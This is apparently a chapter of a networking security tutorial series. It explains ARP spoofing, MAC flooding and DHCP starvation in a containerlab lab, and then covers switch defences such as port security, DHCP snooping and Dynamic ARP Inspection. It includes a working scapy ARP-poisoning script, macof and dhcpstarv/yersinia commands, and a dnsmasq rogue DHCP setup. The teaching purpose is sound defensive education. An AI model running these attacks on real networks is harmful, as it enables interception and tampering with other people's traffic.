---
title: "Layer 2 attacks: ARP spoofing, MAC flooding and DHCP starvation"
description: "Whoever controls layer 2 reads and modifies all the traffic above it. The three classic LAN attacks, how they work in the lab and how a managed switch stops them."
slug: "layer2-attacks-arp-spoofing"
date: 2026-08-04T09:00:00+02:00
lastmod: 2026-12-24T17:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - Attacks
    - Packet Analysis
keywords:
    - ARP spoofing
    - MAC flooding
    - DHCP starvation
    - sicurezza livello 2
image: "cover-en.jpg"
toc: true
links:
  - title: "RFC 826 — Address Resolution Protocol"
    description: "The standard that defines ARP, a protocol with no authentication at all."
    website: https://www.rfc-editor.org/rfc/rfc826
  - title: "Open vSwitch — documentation"
    description: "The switch used in the lab to reproduce access and trunk ports."
    website: https://docs.openvswitch.org/
  - title: "Scapy"
    description: "The Python library for building and sending custom packets."
    website: https://scapy.net/
---

## Why it matters

In the [previous chapter]({{< relref "post/threat-modeling-networks" >}}) the highest risk threat
after the guest network was T2: a device already inside the LAN that puts itself in the middle of the
traffic. Here we make it concrete.

Layer 2 is the one almost nobody looks at. A perimeter firewall does not see what happens
_inside_ the LAN, and the protocols a LAN rests on were born with no authentication whatsoever: ARP dates
from 1982, DHCP from 1993. Whoever manages to plug into a switch port can, with a few packets,
become the man in the middle between two machines that think they are alone.

All the examples run in the containerlab lab described in the
[roadmap]({{< relref "post/network-security-roadmap" >}}): three nodes (`attacker`, `victim`,
`gateway`) attached to an Open vSwitch switch. Don't try any of this on a network that isn't
yours.

## ARP spoofing: poisoning the cache

### How it works

When `victim` (10.0.0.10) wants to talk to `gateway` (10.0.0.1), it doesn't know its MAC
address. It broadcasts an ARP request: "who has 10.0.0.1?". The gateway replies with its MAC,
and the victim caches it. The problem: ARP also accepts replies nobody asked for, and
does not verify who sends them.

The attacker exploits exactly this. They send the victim a fake ARP reply ("10.0.0.1 is
me") and the gateway another one ("10.0.0.10 is me"). From that moment all traffic between the two
goes through the attacker.

```mermaid
sequenceDiagram
    participant V as victim 10.0.0.10
    participant A as attacker 10.0.0.66
    participant G as gateway 10.0.0.1
    Note over A: sends fake ARP replies, repeatedly
    A->>V: 10.0.0.1 is-at MAC_attacker
    A->>G: 10.0.0.10 is-at MAC_attacker
    V->>A: traffic for the gateway (thinks it is G)
    A->>G: forwards it (stays in the middle)
    G->>A: replies for the victim
    A->>V: forwards them
    Note over A: reads and can modify everything
```

### The attack

With scapy a few lines are enough. The script sends a pair of fake replies every two seconds, because
ARP caches expire and need to be "refreshed":

```python
from scapy.all import ARP, send

victim, gateway = "10.0.0.10", "10.0.0.1"

def poison():
    # op=2 is an ARP reply; psrc is the IP we pretend to be
    send(ARP(op=2, pdst=victim,  psrc=gateway), verbose=False)
    send(ARP(op=2, pdst=gateway, psrc=victim),  verbose=False)

while True:
    poison()
    __import__("time").sleep(2)
```

For the attacker to stay in the middle without breaking the connection, they must forward the
packets they receive:

```bash
# on the attacker node: forward packets instead of dropping them
sysctl -w net.ipv4.ip_forward=1
```

From `victim`, before and after the attack, the ARP cache shows the change:

```bash
victim:~$ ip neigh show 10.0.0.1
10.0.0.1 dev eth1 lladdr 00:aa:...:gw REACHABLE      # before: gateway MAC
10.0.0.1 dev eth1 lladdr 00:bb:...:att REACHABLE     # after: attacker MAC
```

## MAC flooding: turning the switch into a hub

A switch learns which MAC sits behind which port and stores the pair in the **CAM table**. When
the table is full, many switches go _fail-open_: they forward unknown frames to **all**
ports, like an old hub. The attacker can then sniff traffic that is not meant for them.

```bash
# macof (from the dsniff package) fills the CAM table with random MACs
macof -i eth1
```

> Lab note: real CAM table fail-open is a behaviour of hardware switches. Neither Linux
> bridges nor Open vSwitch reproduce it faithfully (they handle exhaustion differently).
> To really see it you need a Cisco switch in GNS3, which we use in chapter 03 for DTP.

## DHCP starvation and rogue DHCP

The attack has two stages. First **starvation**: the attacker asks the legitimate DHCP server for every
available address, with lots of different MACs, until the pool is exhausted. Then **rogue DHCP**:
they start their own DHCP server, which is now the only one answering. It hands victims a gateway and
a DNS that the attacker controls.

```bash
# phase 1: exhaust the legitimate server's pool
dhcpstarv -i eth1          # or: yersinia dhcp -attack 1

# phase 2: the fake server hands itself out as gateway and DNS
# (minimal dnsmasq on the attacker node)
dnsmasq --interface=eth1 --dhcp-range=10.0.0.100,10.0.0.200,1h \
        --dhcp-option=3,10.0.0.66 --dhcp-option=6,10.0.0.66
```

The result is the same as ARP spoofing (the attacker becomes the gateway), but here the victims
ask for it themselves.

## The defence

All three defences live on the switch, not on the hosts. On a managed switch you enable them with
three features that work together.

```text {hl_lines=[2,5,9,14,15]}
! DHCP snooping: only "trust" ports may host a DHCP server -> blocks rogue DHCP
ip dhcp snooping
ip dhcp snooping vlan 10
! Dynamic ARP Inspection: checks ARP replies against the DHCP snooping table -> blocks ARP spoofing
ip arp inspection vlan 10
!
! user ports: port security limits the MACs per port -> blocks MAC flooding
interface range GigabitEthernet1/0/1 - 24
 switchport port-security
 switchport port-security maximum 2
 switchport port-security violation restrict
! port towards the DHCP server and the other switches
interface GigabitEthernet1/0/48
 ip dhcp snooping trust
 ip arp inspection trust
```

Two lines are often forgotten. `switchport port-security` on its own: without it the limits are written but **not
active**. And `trust` on the port going to the DHCP server: without it the switch drops the good replies too and
nobody gets an address any more. And whoever uses a static IP does not appear in the DHCP snooping table: DAI
needs a static entry for them.

The role of each: **port security** plugs MAC flooding, **DHCP snooping**
decides from which ports a DHCP offer may arrive, and **Dynamic ARP Inspection (DAI)** uses precisely
the table built by DHCP snooping to drop ARP replies that don't match.

With Open vSwitch, which has no DAI, you get the equivalent with OpenFlow rules that pin the
IP–MAC pair per port, or by restricting DHCP server traffic (`udp src port 67`) to a single port.

## Lab

In the `lab-l2.clab.yml` lab:

1. Start a capture on `victim` (`tcpdump -i eth1 -n`).
2. From the `attacker` node, run the ARP spoofing scapy script and enable `ip_forward`.
3. From `victim`, run `ping 10.0.0.1` and watch on `attacker` (with `tcpdump`) that the packets
   go through it.
4. Look at how `ip neigh` changes on `victim`.

{{< rawhtml >}}
<details>
<summary><strong>Question:</strong> why does the victim notice nothing, even though ping keeps working?</summary>
<p>Because the attacker forwards the packets (<code>ip_forward=1</code>): the connection stays alive,
latency goes up very slightly, and at layer 3 (IP) everything looks normal. The only sign is at layer 2:
the MAC associated with the gateway has changed. That is why the defence sits on the switch and looks at MACs,
not on hosts that look at IPs. A tool like <code>arpwatch</code> on the host can report
the MAC change, but it is an alarm, not a defence: it does not stop the attack.</p>
</details>
{{< /rawhtml >}}

## Conclusion

All of this concerns IPv4. IPv6 does not use ARP but has similar problems, with its own defences: they are in
[IPv6 security and RA Guard]({{< relref "post/ipv6-security-ra-guard" >}}).

The three attacks share the same root: at layer 2 nobody verifies identity. The defence
is not making hosts "more secure", but giving the switch the job of checking who
says what: port security, DHCP snooping, Dynamic ARP Inspection. These are features that almost every
managed switch has and almost nobody enables.

There is one piece missing, though: so far we have taken for granted that ports are already assigned
to the right VLAN. In the next chapter we see how an attacker can **jump from one VLAN
to another**, and why the native VLAN is the weak spot.

**Next in the series:** [03 · VLAN hopping and switch hardening]({{< relref "post/vlan-hopping-and-switch-hardening" >}}) ·
[Back to the roadmap]({{< relref "post/network-security-roadmap" >}})
